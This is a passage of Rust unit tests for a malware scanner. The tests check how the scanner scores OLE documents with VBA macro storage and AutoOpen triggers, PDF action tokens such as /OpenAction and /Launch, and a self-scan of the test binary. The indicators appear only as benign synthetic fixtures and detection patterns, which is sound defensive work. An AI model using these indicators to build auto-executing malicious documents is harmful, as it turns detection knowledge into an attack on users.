        assert_eq!(renamed.format, "pdf");
        assert!(
            renamed
                .findings
                .iter()
                .any(|f| f.id == "context.magic-mismatch"),
            "{}",
            renamed.to_json()
        );
    }
    #[test]
    fn ole_macro_autoexec_suspicious_plain_ole_clean() {
        let magic = [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1];
        let utf16 = |s: &str| -> Vec<u8> { s.bytes().flat_map(|b| [b, 0]).collect() };
        // Plain OLE (no macro storage): format named, no points.
        let mut plain = magic.to_vec();
        plain.extend_from_slice(&[0u8; 512]);
        plain.extend_from_slice(b"WordDocument");
        let v = scan_bytes("memo.doc", &plain);
        assert_eq!(v.format, "ole");
        assert_eq!(v.score(), 0, "{}", v.to_json());
        // Macro storage alone: noted, clean-leaning (legit macros exist).
        let mut macro_only = magic.to_vec();
        macro_only.extend_from_slice(&utf16("_VBA_PROJECT"));
        let v = scan_bytes("budget.xls", &macro_only);
        assert!(
            v.findings.iter().any(|f| f.id == "document.ole-macro"),
            "{}",
            v.to_json()
        );
        assert!(v.score() < 20, "{}", v.to_json());
        // Macro + auto-exec trigger name: suspicious.
        let mut auto = macro_only.clone();
        auto.extend_from_slice(&utf16("AutoOpen"));
        let v = scan_bytes("budget.xls", &auto);
        assert!(
            v.findings
                .iter()
                .any(|f| f.id == "document.ole-macro-autoexec"),
            "{}",
            v.to_json()
        );
        assert!(v.score() >= 20, "{}", v.to_json());
        // Trigger word as body text without macro storage: no finding.
        let mut body = magic.to_vec();
        body.extend_from_slice(b"notes about AutoOpen behaviour");
        let v = scan_bytes("memo.doc", &body);
        assert_eq!(v.score(), 0, "{}", v.to_json());
    }
    #[test]
    fn document_tokens_without_magic_score_nothing() {
        // Docs/source mentioning the vocabulary (this file included in
        // spirit) must not flag: magic gates the whole detector.
        let v = scan_bytes(
            "notes.txt",
            b"PDF /OpenAction /JavaScript /Launch and OLE AutoOpen _VBA_PROJECT\n",
        );
        assert!(
            !v.findings.iter().any(|f| f.id.starts_with("document.")),
            "{}",
            v.to_json()
        );
        assert_eq!(v.score(), 0, "{}", v.to_json());
    }
    #[test]
    fn own_binary_not_malicious() {
        // The test binary itself is a benign ELF; must stay under likely-malicious.
        let exe = std::env::current_exe().unwrap();
        let mut v = scan_file(&exe, 256 << 20, &[]);
        // Test binary contains EICAR/ELF/trigger-hash fixtures by
        // construction; exclude Test + the synthetic-fixture finding.
        v.findings
            .retain(|f| f.category != Category::Test && f.id != "behavior.trigger-hash-tmp-exec");
        assert!(
            v.score() < 45,
            "own binary score {} {}",
            v.score(),
            v.to_json()
        );
    }
}
